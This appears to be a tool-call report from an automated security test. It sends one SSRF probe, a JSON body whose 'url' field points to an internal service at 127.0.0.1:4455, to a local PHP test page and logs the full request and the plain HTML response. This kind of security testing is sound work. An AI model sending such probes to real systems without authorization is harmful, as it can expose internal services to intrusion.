# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: test_sku_url_ssrf_json_body_fo
- **Call ID**: 3EyoTBTt1DTTZYjeZCnz4Hr6bPT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"url":"http://127.0.0.1:4455/sku_process","sku":"test123","name":"test","description":"test"}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (327 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 94

{"url":"http://127.0.0.1:4455/sku_process","sku":"test123","name":"test","description":"test"}
[info] remote 127.0.0.1:8081 is open
[info] dns: 168ns, connect: 1.014037ms, server: 14.44788ms, total: 16.057764ms
[info] response: HTTP/1.1 200 OK (body size: 453)
[info] request packet [size:327] saved to /home/djx/yakit-projects/temp/http-request-2262490404.txt
[info] response packet [size:651] saved to /home/djx/yakit-projects/temp/http-response-2174626746.txt
[info] response packet (651 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 06:42:55 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 453

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
    

</body>
</html>

``````````

## STDERR

(empty)
